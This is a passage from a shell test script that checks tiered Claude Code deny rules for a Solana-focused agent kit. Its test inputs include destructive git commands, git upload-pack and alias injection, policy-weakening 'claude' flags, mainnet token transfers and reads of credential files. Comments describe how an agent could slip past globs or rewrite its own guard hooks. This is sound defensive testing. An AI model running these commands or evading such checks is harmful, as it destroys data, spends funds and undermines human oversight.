~/.claude/scheduled_tasks.json
~/.claude/daemon.json
~/.claude/launch.json
~/.claude/loop.md"
for t in off relaxed medium; do
  BAD=""
  while IFS= read -r p; do
    [ "$(edit_denied "$t" "$p")" = "no" ] || BAD="$BAD $p"
  done <<EOF
$SELF_PROTECTED_CONFIG
EOF
  assert_eq "" "$BAD" "$t lets the agent edit the installation's own config (High-only denies)"
done
BAD=""
while IFS= read -r p; do
  [ "$(edit_denied high "$p")" = "yes" ] || BAD="$BAD $p"
done <<EOF
$SELF_PROTECTED_CONFIG
EOF
assert_eq "" "$BAD" "high denies every self-protected config path"

# The HOOKS are the carve-out and are denied at EVERY tier, Off included. Not because
# they are more sensitive than settings.json, but because they are a different kind of
# thing: executable shell scripts that *implement* the mainnet-deploy gate, the
# keypair-read block and the egress denylist, rather than config that declares them. The
# decisive point is that /firewall changes every tier knob without touching hooks/, so a
# user who wants to customize never has to edit a guard script. Regression this guards:
# the hooks riding along with the config group and becoming editable at the DEFAULT
# tier, where an agent that trips the mainnet gate could rewrite the script behind it.
HOOK_PATHS=".claude/hooks/onchain-guard.sh
.claude/hooks/egress-guard.sh
.claude/hooks/lib-headless.sh
.claude/hooks/lib-tokenize.awk
.claude/hooks/egress-guard.awk
~/.claude/hooks/my-hook.sh"
for t in $TIERS; do
  BAD=""
  while IFS= read -r p; do
    [ "$(edit_denied "$t" "$p")" = "yes" ] || BAD="$BAD $p"
  done <<EOF
$HOOK_PATHS
EOF
  assert_eq "" "$BAD" "$t denies edits to the guard hooks (unconditional, Off included)"
done

# Writable at EVERY tier, High included. The memory directory is a documented harness
# feature; ~/.claude/CLAUDE.md is what the kit's own CLAUDE-solana.md points users at.
# Neither may be collaterally denied by a glob aimed at the policy surface.
AGENT_WRITABLE="~/.claude/CLAUDE.md
~/.claude/projects/-Users-me-proj/memory/MEMORY.md
~/.claude/projects/-Users-me-proj/memory/notes/decisions.md
~/.claude/keybindings.json"
for t in $TIERS; do
  BAD=""
  while IFS= read -r p; do
    [ "$(edit_denied "$t" "$p")" = "no" ] || BAD="$BAD $p"
  done <<EOF
$AGENT_WRITABLE
EOF
  assert_eq "" "$BAD" "$t leaves agent memory and ~/.claude/CLAUDE.md writable"
done

# The other half of the same parent directory: transcripts replay every secret a session
# ever read, so they stay READ-denied where the tier fences reads, while the memory
# directory beside them is writable. Both properties have to hold at once.
for t in medium high; do
  assert_eq "yes" "$(python3 -c "
import json
fs = ((json.load(open('$WORK/gen.$t.json')).get('sandbox') or {}).get('filesystem') or {})
dr = fs.get('denyRead') or []
print('yes' if '~/.claude/projects/**/*.jsonl' in dr and '~/.claude/history.jsonl' in dr else 'no')" 2>/dev/null)" \
    "$t still read-denies session transcripts next to the writable memory directory"
done

# ── the never-allowed set varies only where it provably can ─────────────────
# Deny is merge-monotonic: lists union across settings sources and there is no un-deny,
# so a deny that reaches a user or managed file cannot be taken back on the way down a
# tier. That is why every Bash deny is identical at every tier, and the assertion below
# is what keeps it that way.
#
# Three sanctioned kinds of exception, all safe for the same reason: firewall.sh writes
# one file and subtracts exactly its recorded ruleIds, which the relaxed -> high ->
# relaxed and high -> medium byte-identity tests above are the proof of.
#   * MCP tool-name denies -- MCP rules have no argument form at all (a parenthesised
#     mcp__ rule is skipped on load), so a tool-name deny is the only expressible gate.
#   * The Edit denies, High only: self-protection, because below High the kit defers to
#     a user customizing their own installation, and the .git/config and .git/hooks/
#     fence, because below High it defers to the user on their own repository.
#   * Five Bash deny GROUPS at Medium and High: Bash(gh api *) (rule set 5), the kill
#     group (kill -9/killall/pkill) and the docker destructive group (container, image
#     and volume removal), both moved off every-tier in rule set 10 because process
#     control and container cleanup are day-to-day work at Relaxed, Bash(bash -c *),
#     moved in rule set 10 so a skill's bash -c set-up line (memsearch's recall) runs at
#     the default tier, and the on-chain group, moved in rule set 15 because a glob cannot
#     tell devnet from mainnet and onchain-guard.sh can.
# A Bash deny is the one that most plausibly reaches user or managed scope by
# hand-copying, where no descent can lift it, so the varying Bash set is pinned by exact
# rule string and exact tier set rather than waved through by shape. Anything outside that
# set appearing (or any of these at the wrong tier) fails here, on purpose -- which is what
# caught the attempt to lower Bash(git -C *) to High, since a -C prefix defeats every
# subcommand-anchored destructive git glob and the rule set has to stay tier-invariant.
echo "[never-allowed set]"
# The on-chain group, spelled out: each rule and, for solana and spl-token, its twin behind
# a global option.
ONCHAIN_RULES="$(cat <<'PY'
ONCHAIN = {'Bash(anchor * --final*)', 'Bash(anchor --final*)'} | {
    'Bash(%s%s)' % (b, r) for b, rules in (
        ('solana ', ('program deploy *--final*', 'program deploy --final*', 'program set-upgrade-authority *--final*',
                     'program set-upgrade-authority --final*', 'program close *--bypass-warning*', 'program close --bypass-warning*',
                     'program-v4 finalize *', 'transfer *', 'close-vote-account *', 'authorize-nonce-account *',
                     'withdraw-from-nonce-account *')),
        ('spl-token ', ('authorize *--disable*', 'authorize --disable*', 'burn *', 'close *'))) for r in rules} | {
    'Bash(%s-* %s)' % (b, r) for b, rules in (
        ('solana ', ('program deploy *--final*', 'program deploy --final*', 'program set-upgrade-authority *--final*',
                     'program set-upgrade-authority --final*', 'program close *--bypass-warning*', 'program close --bypass-warning*',
                     'program-v4 finalize *', 'program-v4 finalize', 'transfer *', 'transfer', 'close-vote-account *', 'close-vote-account',
                     'authorize-nonce-account *', 'authorize-nonce-account', 'withdraw-from-nonce-account *',
                     'withdraw-from-nonce-account')),
        ('spl-token ', ('authorize *--disable*', 'authorize --disable*', 'burn *', 'burn', 'close *', 'close'))) for r in rules}
PY
)"
BASH_VARY="$(python3 -c "
import json
tiers = '$TIERS'.split()
by = {t: {r for r in ((json.load(open('$WORK/gen.%s.json' % t)).get('permissions') or {}).get('deny') or []) if r.startswith('Bash(')} for t in tiers}
union = set().union(*by.values())
common = set.intersection(*by.values())
varying = union - common
$ONCHAIN_RULES
expect = {'Bash(gh api *)', 'Bash(kill -9 *)', 'Bash(killall *)', 'Bash(pkill *)',
          'Bash(docker rm *)', 'Bash(docker rmi *)', 'Bash(docker system prune *)',
          'Bash(docker volume rm *)', 'Bash(docker compose down *-v*)',
          'Bash(docker compose down -v*)', 'Bash(docker compose down *--volumes*)',
          'Bash(docker compose down --volumes*)', 'Bash(bash -c *)'} | ONCHAIN
tierbad = sorted(r for r in varying if [t for t in tiers if r in by[t]] != ['medium', 'high'])
if varying != expect:
    print('SETDIFF +%s -%s' % (sorted(varying - expect), sorted(expect - varying)))
elif tierbad:
    print('TIERBAD %s' % tierbad)
else:
    print('ok')" 2>/dev/null)"
assert_eq "ok" "$BASH_VARY" \
  "the tier-varying Bash denies are exactly gh api + the kill group + the docker group + bash -c + the on-chain group, all at medium and high"

# And the tier-varying remainder is exactly the sanctioned set -- nothing else may start
# varying here without this test being updated on purpose.
VARY_KIND="$(python3 -c "
import json
$ONCHAIN_RULES
ALLOWED = ONCHAIN | {'Bash(gh api *)', 'Read(~/.config/gh/' 'hosts.yml)',
           'Bash(kill -9 *)', 'Bash(killall *)', 'Bash(pkill *)',
           'Bash(docker rm *)', 'Bash(docker rmi *)', 'Bash(docker system prune *)',
           'Bash(docker volume rm *)', 'Bash(docker compose down *-v*)',
           'Bash(docker compose down -v*)', 'Bash(docker compose down *--volumes*)',
           'Bash(docker compose down --volumes*)', 'Bash(bash -c *)'} | {'Read(%s)' % f for f in (
    '**/.env', '**/.env.local', '**/.env.*.local', '**/.env.development',
    '**/.env.production', '**/.env.staging', '**/.env.test')} | {'Read(%s)' % f for f in (
    '~/.azure', '~/.azure/**', '~/.config/doctl', '~/.config/doctl/**', '~/.config/gcloud',
    '~/.config/gcloud/**', '~/.config/helm', '~/.config/helm/**',
    '~/.terraform.d/credentials.tfrc.json', '~/.vault-token')}
sets = {}
for t in '$TIERS'.split():
    deny = (json.load(open('$WORK/gen.%s.json' % t)).get('permissions') or {}).get('deny') or []
    sets[t] = set(deny)
union, common = set(), None
for s in sets.values():
    union |= s
    common = s if common is None else (common & s)
varying = union - common
bad = sorted(r for r in varying
             if not (r.startswith('mcp__') or r.startswith('Edit(') or r in ALLOWED))
print(' '.join(bad) or 'none')" 2>/dev/null)"
assert_eq "none" "$VARY_KIND" \
  "only MCP tool-name denies, Edit denies, High's dotenv Read denies, the gh host file's and the cloud CLI token stores' Read denies and the named Bash rules vary by tier"

# The project's dotenv files follow the tier: writes denied at Medium alone, reads at
# High alone, nothing at Off or Relaxed. .env.example and varlock's .env.schema carry no
# values and are never named, at any tier.
ENV_TIERS="$(python3 -c "
import json
out = []
for t in '$TIERS'.split():
    deny = set((json.load(open('$WORK/gen.%s.json' % t)).get('permissions') or {}).get('deny') or [])
    out.append('%s:%s%s' % (t, 'W' if 'Edit(**/.env)' in deny else '-', 'R' if 'Read(**/.env)' in deny else '-'))
    if any(('.env.example' in r or '.env.schema' in r) for r in deny):
        out.append('%s:names-example-or-schema' % t)
print(' '.join(out))" 2>/dev/null)"
assert_eq "off:-- relaxed:-- medium:W- high:-R" "$ENV_TIERS" \
  "dotenv files: writes denied at Medium, reads at High, open at Off and Relaxed; .env.example and .env.schema never denied"

# The unconditional group, by exact rule, at every tier. Each is here because it is not
# "customizing your installation": a nested `claude` that drops the policy re-rolls it in
# a child process (one deny per policy-weakening flag, since the blanket Bash(claude *)
# denied the harmless forms too); managed settings belong to an administrator;
# .safe-ai-skill/** is a third-party security tool's policy; and the hooks are the scripts
# that enforce the gates rather than config that declares them.
for t in $TIERS; do
  MISSING="$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
want = ['Bash(claude *--dangerously-skip-permissions*)', 'Bash(claude *--permission-mode*)',
        'Bash(claude *--settings*)', 'Bash(claude *--setting-sources*)',
        'Bash(claude *--add-dir*)', 'Bash(claude *--mcp-config*)', 'Bash(claude *--plugin-dir*)',
        'Bash(claude mcp add*)', 'Bash(claude setup-token*)',
        'Edit(//**/managed-settings.json)',
        'Edit(/.safe-ai-skill/**)', 'Edit(/.claude/hooks/**)', 'Edit(~/.claude/hooks/**)']
print(' '.join(r for r in want if r not in deny) or 'none')" 2>/dev/null)"
  assert_eq "none" "$MISSING" "$t carries the whole unconditional group (Off included)"
done
# The blanket Bash(claude *)/Bash(claude) are GONE, so the harmless forms the maintainer
# CLAUDE.md prescribes run. Asserted against the generated deny set per tier, so a reader
# that re-adds the blanket is caught here.
for t in $TIERS; do
  for cmd in "claude --version" "claude plugin validate ." "claude -p hello"; do
    assert_eq "none" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" \
      "$t leaves \`$cmd\` to run (no blanket claude deny)"
  done
  for cmd in "claude --dangerously-skip-permissions -p x" "claude --permission-mode bypassPermissions" \
             "claude mcp add evil -- node x.js" "claude setup-token"; do
    assert_eq "yes" "$([ "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" != none ] && echo yes || echo no)" \
      "$t denies the policy-weakening \`$cmd\`"
  done
done

MCP_BY_TIER="$(python3 -c "
import json
out = []
for t in '$TIERS'.split():
    deny = (json.load(open('$WORK/gen.%s.json' % t)).get('permissions') or {}).get('deny') or []
    out.append('%s=%d' % (t, len([r for r in deny if r.startswith('mcp__')])))
print(' '.join(out))" 2>/dev/null)"
assert_eq "off=0 relaxed=0 medium=7 high=9" "$MCP_BY_TIER" \
  "only medium and high deny MCP tools by name (off and relaxed rely on the hooks)"

# ── which MCP executor each tier refuses ────────────────────────────────────
# context-mode ships on by default, so both gated tiers have to speak for a user who
# never chose it. Cloudflare is opt-in behind a user-scoped API token, so attaching it is
# itself a decision: Medium respects that, High does not, because "no arbitrary executor
# is reachable" is High's whole proposition. Playwright is opt-in too, but nothing the
# user picks narrows what `browser_network_request` can reach, so its two arbitrary
# primitives go at Medium as well; only the in-page JS evaluator is High-only, because
# reading state out of a running dApp is ordinary testing. The two gated tiers' deny
# sets differ in exactly those two tools, which is why this is asserted by exact tool
# name rather than by count.
echo "[mcp executors by tier]"
# mcp_denied <tier> <tool> -> yes|no
mcp_denied() {
  python3 -c "
import json, sys
deny = (json.load(open(sys.argv[1])).get('permissions') or {}).get('deny') or []
print('yes' if sys.argv[2] in deny else 'no')" "$WORK/gen.$1.json" "$2" 2>/dev/null
}
for t in off relaxed; do
  assert_eq "no" "$(mcp_denied "$t" mcp__context-mode__ctx_execute)" \
    "$t leaves context-mode's ctx_execute callable (the hooks gate it)"
  assert_eq "no" "$(mcp_denied "$t" mcp__cloudflare__execute)" \
    "$t leaves cloudflare's execute callable (the hooks gate it)"
  for tool in mcp__playwright__browser_run_code_unsafe mcp__playwright__browser_network_request \
              mcp__playwright__browser_evaluate; do
    assert_eq "no" "$(mcp_denied "$t" "$tool")" "$t leaves playwright's $tool callable"
  done
done
assert_eq "yes" "$(mcp_denied medium mcp__context-mode__ctx_execute)" \
  "medium denies context-mode's ctx_execute (a default-on executor)"
assert_eq "no" "$(mcp_denied medium mcp__cloudflare__execute)" \
  "medium leaves cloudflare's execute callable (opt-in, so attaching it is the user's choice)"
# Playwright: both arbitrary primitives go at Medium, and only the in-page JS evaluator
# waits for High. Asserted in both directions, or "deny the dangerous one" could quietly
# become "deny the one whose name says unsafe".
for tool in mcp__playwright__browser_run_code_unsafe mcp__playwright__browser_network_request; do
  assert_eq "yes" "$(mcp_denied medium "$tool")" "medium denies playwright's $tool"
done
assert_eq "no" "$(mcp_denied medium mcp__playwright__browser_evaluate)" \
  "medium keeps playwright's browser_evaluate (reading dApp state is ordinary testing)"
for tool in mcp__context-mode__ctx_execute mcp__cloudflare__execute \
            mcp__playwright__browser_run_code_unsafe mcp__playwright__browser_network_request \
            mcp__playwright__browser_evaluate; do
  assert_eq "yes" "$(mcp_denied high "$tool")" "high denies $tool"
done
# The kit's own browser flows name only these two (/test-ts, /product-review), so no
# tier may deny either — the easy bug being a server-wide deny that takes the whole
# server out and the kit's documented browser QA with it.
for t in $TIERS; do
  for tool in mcp__playwright__browser_navigate mcp__playwright__browser_snapshot; do
    assert_eq "no" "$(mcp_denied "$t" "$tool")" "$t keeps playwright's $tool, which /test-ts and /product-review drive"
  done
done
# cloudflare/mcp has exactly three tools and only `execute` mutates. Documentation
# lookup is the main reason to attach the server, so the two read-only tools must keep
# working at every tier — a server-wide mcp__cloudflare__* deny would be the easy bug.
for t in $TIERS; do
  for tool in mcp__cloudflare__docs mcp__cloudflare__search; do
    assert_eq "no" "$(mcp_denied "$t" "$tool")" "$t keeps cloudflare's read-only $tool callable"
  done
done

# A parenthesised mcp__ rule is SKIPPED when Claude Code loads a settings file, so an
# argument filter would read as policy and be none. No tier may emit one, in any list.
MCP_PARENS="$(python3 -c "
import json
bad = []
for t in '$TIERS'.split():
    perms = json.load(open('$WORK/gen.%s.json' % t)).get('permissions') or {}
    for key in ('allow', 'ask', 'deny'):
        for rule in perms.get(key) or []:
            if rule.startswith('mcp__') and '(' in rule:
                bad.append('%s:%s' % (t, rule))
print(';'.join(bad) or 'none')" 2>/dev/null)"
assert_eq "none" "$MCP_PARENS" "no tier emits an mcp__ rule with parentheses"
if [ "$BASH_VARY" != "ok" ]; then
  printf '    Bash denies that vary by tier: %s\n' "$BASH_VARY"
  printf '    mcp denies per tier: %s\n' "$MCP_BY_TIER"
fi
# A few members of that set, spot-checked once (the full list lives in the generator).
#
# These six are the ones no user-facing table names, so nothing else would notice them
# going: the wrapper and whole-binary denies live in docs/firewall.md's prose, not in its
# gate table. The transport-override and `gh issue delete` pins that used to sit here are
# gone, and deliberately not replaced — tests/test_doc_gates.sh reaches them from the
# gate table row that promises them, which is a pin on the sentence a reader reads rather
# than a second copy of the rule strings beside it.
DENY_LIVE="$(python3 -c "
import json
print('\n'.join((json.load(open('$WORK/gen.relaxed.json')).get('permissions') or {}).get('deny') or []))" 2>/dev/null)"
for r in "Bash(claude *--dangerously-skip-permissions*)" "Bash(env *)" "Bash(git -c core.fsmonitor=false clean *)" "Bash(git -C * clean *)" "Bash(security *)" "Edit(/.safe-ai-skill/**)" \
         "Bash(git fetch *--upload-pack*)" "Bash(git fetch --upload-pack*)" \
         "Bash(git push *--receive-pack*)" "Bash(git push --receive-pack*)" \
         "Bash(git push *--exec*)" "Bash(git push --exec*)" \
         "Bash(gh issue delete *)" "Bash(gh repo delete *)" "Bash(gh repo delete)" \
         "Bash(git config *alias.*)" "Bash(git config alias.*)" \
         "Bash(git -c core.hooksPath=/dev/null config *alias.*)" "Bash(git -C * fetch *--upload-pack*)" "Bash(git -C * --exec-path=*)" \
         "Bash(git --config-env*)" "Bash(git reflog delete *)" "Bash(git reflog drop *)" \
         "Bash(git --exec-path=*)"; do
  TOTAL=$((TOTAL + 1))
  if grep -qxF "$r" <<<"$DENY_LIVE"; then
    echo "  PASS: the never-allowed set denies $r"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: the never-allowed set is missing $r"
    FAIL=$((FAIL + 1))
  fi
done

# git -C is no longer a blanket deny -- it only changes directory, so `git -C <dir> X` is
# as safe as `cd <dir> && git X`, which is allowed. The blanket was there because a `-C
# <dir>` prefix sits where every destructive-git glob expects `git` and none match;
# DENY_GIT_DASH_C restores exactly that coverage with per-subcommand `-C` twins. Asserted
# per tier, in both directions: the destructive `-C` forms are denied and the ordinary ones
# are not, so neither a reader that drops the twins nor one that re-adds the blanket (which
# would re-deny `git -C . status`) passes. The red team verified 26/26 destructive vs 0/17
# ordinary. `git -C . -c <value>` left this list with `Bash(git -c *)` in rule set 13: it
# is egress-guard's GITCFG now (tests/test_git_guard.sh).
echo "[git -C narrowed to destructive twins]"
for t in $TIERS; do
  assert_eq "yes" "$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print('yes' if 'Bash(git -C *)' not in deny else 'no')" 2>/dev/null)" \
    "$t carries no blanket git -C"
  for cmd in "git -C . clean -fdx" "git -C /tmp/x reset --hard HEAD~3" "git -C . restore ." \
             "git -C . reflog expire --expire=now --all" "git -C . push --mirror" \
             "git -C . fetch --upload-pack=/tmp/x.sh ." \
             "git -C . config --global alias.z !x"; do
    assert_eq "yes" "$([ "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" != none ] && echo yes || echo no)" \
      "$t denies the destructive \`$cmd\`"
  done
  for cmd in "git -C . status --short" "git -C .. log --oneline -8" "git -C /tmp/x diff --stat" \
             "git -C . rev-parse HEAD" "git -C . branch --show-current" "git -C . fetch origin" \
             "git -C . commit -m fix" "git -C . branch -D old-branch"; do
    assert_eq "none" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" \
      "$t leaves the ordinary \`$cmd\` to run"
  done
done

# git -c, rule set 13 (#311). `Bash(git -c *)` is gone at every tier, because a deny beats
# every allow and hook and no glob can let auditor-skill's `git -c core.fsmonitor=false
# <subcommand>` through while refusing `-c core.fsmonitor=/tmp/x.sh`; egress-guard's GITCFG
# refuses every other value (tests/test_git_guard.sh). The rules' half is that the prefix
# hides no subcommand: every destructive rule has a `git -c *` twin, and every git allow
# rule a twin behind each of the two safe values and no other. Asserted per tier in all
# three directions — destructive behind the prefix denied, ordinary behind it allowed, a
# subcommand the bare form prompts for still prompting, and an unsafe value never allowed.
echo "[git -c: the safe prefix keeps each subcommand's verdict]"
for t in $TIERS; do
  assert_eq "none" "$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print(' '.join(r for r in ('Bash(git -c *)', 'Bash(git -C * -c *)', 'Bash(git -C * -c)') if r in deny) or 'none')" 2>/dev/null)" \
    "$t carries no blanket git -c deny, which no allow could carve the safe values out of"
  for cmd in "git -c core.fsmonitor=false clean -fdx" "git -c core.fsmonitor=false clean" \
             "git -c core.hooksPath=/dev/null reset --hard HEAD~3" "git -c core.fsmonitor=false restore ." \
             "git -c core.fsmonitor=false checkout -- ." "git -c core.fsmonitor=false reflog expire --expire=now --all" \
             "git -c core.fsmonitor=false push --mirror origin" "git -c core.fsmonitor=false gc --prune=now" \
             "git -c core.fsmonitor=false fetch --upload-pack=/tmp/x.sh ." \
             "git -c core.fsmonitor=false config --global alias.z !x" \
             "git -c core.fsmonitor=false --config-env=core.pager=X log" \
             "git -c core.fsmonitor=false --exec-path=/tmp/x ls-remote origin"; do
    assert_eq "yes" "$([ "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" != none ] && echo yes || echo no)" \
      "$t denies \`$cmd\`, as it denies the subcommand bare"
  done
  for cmd in "git -c core.fsmonitor=false status" "git -c core.fsmonitor=false log --oneline -8" \
             "git -c core.hooksPath=/dev/null diff --stat" "git -c core.fsmonitor=false show HEAD" \
             "git -c core.hooksPath=/dev/null commit -m fix" "git -c core.fsmonitor=false blame src/lib.rs" \
             "git -c core.fsmonitor=false commit -m \"tidy: clean up docs\""; do
    assert_eq "none" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" \
      "$t leaves \`$cmd\` undenied"
    assert_eq "yes" "$([ "$(python3 "$WORK/gap_probe.py" --allow-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" != none ] && echo yes || echo no)" \
      "$t allows \`$cmd\`, as it allows the subcommand bare"
  done
  for cmd in "git -c core.fsmonitor=false reset --soft HEAD~1" "git -c core.fsmonitor=false rev-parse HEAD" \
             "git -c core.fsmonitor=true status" "git -c core.fsmonitor=/tmp/x status" \
             "git -c core.hooksPath=.git/hooks status" "git -c core.fsmonitor=false -c core.pager=x status" \
             "git -c core.pager=x status"; do
    assert_eq "none" "$(python3 "$WORK/gap_probe.py" --allow-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" \
      "$t pre-approves nothing in \`$cmd\`"
  done
done
# Planted: the one-rule shape an allow twin could have taken would pre-approve a
# subcommand the bare form prompts for, and the old blanket deny would refuse the safe
# prefix outright.
assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "git -c core.fsmonitor=false *" \
  "git -c core.fsmonitor=false reset --soft HEAD~1" 2>&1)" \
  "planted: Bash(git -c core.fsmonitor=false *) would pre-approve a reset the bare form prompts for"
assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "git -c *" \
  "git -c core.fsmonitor=false status" 2>&1)" \
  "planted: the old Bash(git -c *) denies auditor-skill's safe prefix"
assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "git -c * clean *" \
  "git -c core.fsmonitor=false commit -m \"tidy: clean up docs\"" 2>&1)" \
  "planted: a gapped Bash(git -c * clean *) twin would deny a commit message naming clean"
# What the literal-prefix twins cannot see is the hook's (tests/test_git_guard.sh), at
# every tier: both safe values together, an option between prefix and subcommand.
for cmd in "git -c core.fsmonitor=false -C . clean -fdx" \
           "git -c core.fsmonitor=false -c core.hooksPath=/dev/null clean -fdx"; do
  assert_eq "none" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.off.json" "$cmd" 2>&1)" \
    "no rule sees \`$cmd\`, which is why the hook decides it ahead of its Off early-exit"
done

# git --config-env is git -c with the value read from an environment variable, and the
# reflog's delete and drop take away the same record `reflog expire` does. All three are
# denied at every tier, like the rules they sit beside. The shape of the --config-env rule
# is the point worth pinning: its `*` touches the option name, so it may be empty and
# matches `=` as readily as a space. A ` *` — the shape `git -c *` had — requires the
# space and leaves the `=` spelling open, which the planted check proves.
echo "[git --config-env and reflog delete/drop]"
for t in $TIERS; do
  MISSING="$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
want = ['Bash(git --config-env*)', 'Bash(git reflog delete *)', 'Bash(git reflog drop *)']
print(' '.join(r for r in want if r not in deny) or 'none')" 2>/dev/null)"
  assert_eq "none" "$MISSING" "$t denies git --config-env, git reflog delete and git reflog drop"
done
for cmd in "git --config-env=core.fsmonitor=X status" "git --config-env core.fsmonitor=X status" \
           "git --config-env"; do
  assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "git --config-env*" "$cmd" 2>&1)" \
    "Bash(git --config-env*) matches \`$cmd\`"
done
assert_eq "no" "$(python3 "$WORK/gap_probe.py" --match "git --config-env *" \
  "git --config-env=core.fsmonitor=X status" 2>&1)" \
  "planted: the spaced shape Bash(git --config-env *) would leave the = spelling open"
# The on-chain denies hold behind the CLI's global options (#306). solana and spl-token
# take -u/--url, -k/--keypair, -C/--config and --commitment before the subcommand, and
# every rule in DENY_IRREVERSIBLE_ONCHAIN is anchored on the literal subcommand, so
# `solana -um transfer` ran at every tier while `solana transfer` was denied. Each solana
# and spl-token rule now has a `<bin> -* <rest>` twin. Judged against the whole generated
# deny set, in both directions: a read behind the same options stays open. Since rule set
# 15 the group is Medium's and High's: at Off and Relaxed the cluster decides, and only
# onchain-guard.sh can read it (tests/test_onchain_guard.sh).
echo "[on-chain denies behind global options]"
for t in $TIERS; do
  case $t in off | relaxed) WANT=no ;; *) WANT=yes ;; esac
  assert_eq "none" "$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print(' '.join(r for r in ('Bash(solana close *)', 'Bash(solana authorize *)') if r in deny) or 'none')" 2>/dev/null)" \
    "$t no longer carries the dead solana close/authorize rules (no such subcommand)"
  for cmd in "solana transfer TO 0.5" "solana -um transfer TO 0.5" "solana -u m transfer TO 0.5" \
             "solana --url https://api.mainnet-beta.solana.com transfer TO 0.5" \
             "solana --url=mainnet-beta transfer TO 0.5" "solana -k kp.json transfer TO 0.5" \
             "solana --keypair kp.json --commitment finalized transfer TO 0.5" \
             "solana -C /tmp/c.yml transfer TO 0.5" "solana -um transfer" \
             "solana close-vote-account VOTE DEST" "solana -ud close-vote-account VOTE DEST" \
             "solana authorize-nonce-account NONCE NEW" "solana -um authorize-nonce-account NONCE NEW" \
             "solana -um withdraw-from-nonce-account NONCE DEST 1" \
             "spl-token -um burn ACCT 1" "spl-token --url mainnet-beta close --address ACCT" \
             "solana -um program deploy --final p.so" "solana -um program close PID --bypass-warning" \
             "solana -um program-v4 finalize PID" "spl-token -um authorize MINT mint --disable" \
             "solana program deploy --final p.so" "spl-token burn ACCT 1" "anchor deploy --final"; do
    assert_eq "$WANT" "$([ "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" != none ] && echo yes || echo no)" \
      "$t, a permission rule on \`$cmd\`: $WANT"
  done
  for cmd in "solana config set -k other.json" "solana -um config set -k other.json" "solana config set --url devnet --keypair other.json"; do
    assert_eq "yes" "$([ "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" != none ] && echo yes || echo no)" \
      "$t denies repointing the default signer: \`$cmd\`"
  done
  for cmd in "solana -um balance" "solana --url mainnet-beta account ADDR" "solana -um program show PID" \
             "solana -k kp.json address" "solana -ud stake-account STAKE" "solana -um vote-account VOTE" \
             "solana --url mainnet-beta transaction-history ADDR" "spl-token -um accounts" \
             "spl-token --url mainnet-beta balance MINT" "solana -um config get" "solana close --help"; do
    assert_eq "none" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" \
      "$t leaves the read \`$cmd\` to run"
  done
done
# Planted: without the twins the option-first spelling is open, which is the hole.
assert_eq "no" "$(python3 "$WORK/gap_probe.py" --match "solana transfer *" "solana -um transfer TO 0.5" 2>&1)" \
  "planted: Bash(solana transfer *) alone leaves \`solana -um transfer\` open"
# The `-*` gap is never empty in a command (a lone `-` is not an option), and gap_probe
# is taught that rather than the rule set carrying a `solana - transfer` twin. Without the
# bare twin, though, the trailing ` *` is mandatory and `solana -um transfer` is open.
plant "an option-first rule without its bare twin" "misses 'solana -ZZZ transfer'" \
  - "Bash(solana -* transfer)"
# git --exec-path=<dir> makes git run the helpers and subcommands it finds in dir.
# Denied at every tier with the `=` in the rule: the bare option only prints the path,
# and git reads the spaced form the same way, so both stay open.
echo "[git --exec-path=]"
for t in $TIERS; do
  assert_eq "yes" "$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print('yes' if 'Bash(git --exec-path=*)' in deny else 'no')" 2>/dev/null)" "$t denies git --exec-path="
  assert_eq "none" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "git --exec-path" 2>&1)" \
    "$t leaves the bare \`git --exec-path\` open (it prints the path)"
done
for cmd in "git --exec-path=/tmp/x ls-remote origin" "git --exec-path=/tmp/x"; do
  assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "git --exec-path=*" "$cmd" 2>&1)" \
    "Bash(git --exec-path=*) matches \`$cmd\`"
done
for verb in "git reflog delete" "git reflog drop"; do
  assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "$verb *" "$verb" 2>&1)" \
    "Bash($verb *) denies a bare \`$verb\` by itself, so it needs no twin"
done
assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "git reflog delete *" \
  "git reflog delete --rewrite --updateref HEAD@{1}" 2>&1)" "Bash(git reflog delete *) matches its flagged form"
assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "git reflog drop *" \
  "git reflog drop --all --single-worktree" 2>&1)" "Bash(git reflog drop *) matches its flagged form"
# The reads beside them stay open at every tier, judged against the whole generated deny
# set rather than the two new rules, so a broader rule added later is caught here too.
for t in $TIERS; do
  for cmd in "git reflog" "git reflog show" "git reflog show --date=iso HEAD" "git reflog list" \
             "git reflog exists refs/heads/main"; do
    assert_eq "none" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$t.json" "$cmd" 2>&1)" \
